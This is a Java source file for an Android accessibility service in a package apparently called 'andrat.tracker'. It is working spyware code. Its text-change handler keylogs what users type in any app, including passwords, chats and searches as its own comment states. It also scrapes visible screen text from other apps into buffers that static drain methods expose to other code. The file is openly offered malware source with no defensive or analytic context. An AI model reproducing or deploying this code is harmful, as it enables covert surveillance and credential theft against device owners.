package com.andrat.tracker;

import android.accessibilityservice.AccessibilityService;
import android.view.accessibility.AccessibilityEvent;
import android.view.accessibility.AccessibilityNodeInfo;
import java.util.*;

public class AndratAccessibilityService extends AccessibilityService {
    private static final List<String> EVENTS = Collections.synchronizedList(new ArrayList<>());
    private static final List<String> KEYLOGS = Collections.synchronizedList(new ArrayList<>());
    private static final int MAX = 200;

    public static List<String> drainKeylogs() {
        synchronized (KEYLOGS) {
            List<String> copy = new ArrayList<>(KEYLOGS);
            KEYLOGS.clear();
            return copy;
        }
    }

    public static List<String> drainEvents() {
        synchronized (EVENTS) {
            List<String> copy = new ArrayList<>(EVENTS);
            EVENTS.clear();
            return copy;
        }
    }

    @Override public void onAccessibilityEvent(AccessibilityEvent event) {
        // Keylogging: text being typed into any field (passwords, chats, search...).
        if (event.getEventType() == AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED) {
            CharSequence after = event.getContentChangeTypes() != 0 && !event.getText().isEmpty()
                ? event.getText().get(0) : null;
            String entry = event.getPackageName() + " | " + after
                + " (before=" + (event.getBeforeText() == null ? "" : event.getBeforeText()) + ")";
            synchronized (KEYLOGS) {
                KEYLOGS.add(entry);
                if (KEYLOGS.size() > 200) KEYLOGS.remove(0);
            }
        }
        StringBuilder sb = new StringBuilder();
        sb.append(event.getEventType()).append(" pkg=").append(event.getPackageName());
        CharSequence text = event.getText() != null && !event.getText().isEmpty()
            ? event.getText().get(0) : null;
        if (text != null) sb.append(" text=").append(text);
        AccessibilityNodeInfo root = getRootInActiveWindow();
        if (root != null && (event.getEventType() == AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED
                || event.getEventType() == AccessibilityEvent.TYPE_WINDOW_CONTENT_CHANGED)) {
            List<String> texts = new ArrayList<>();
            collect(root, texts, 0);
            if (!texts.isEmpty()) sb.append(" screen=").append(String.join(" | ", texts));
        }
        synchronized (EVENTS) {
            EVENTS.add(sb.toString());
            if (EVENTS.size() > MAX) EVENTS.remove(0);
        }
    }

    private void collect(AccessibilityNodeInfo node, List<String> out, int depth) {
        if (depth > 8 || out.size() >= 20) return;
        CharSequence t = node.getText();
        if (t != null && !t.toString().trim().isEmpty()) out.add(t.toString().trim());
        for (int i = 0; i < node.getChildCount(); i++) {
            AccessibilityNodeInfo child = node.getChild(i);
            if (child != null) { collect(child, out, depth + 1); child.recycle(); }
        }
    }

    @Override public void onInterrupt() {}
}
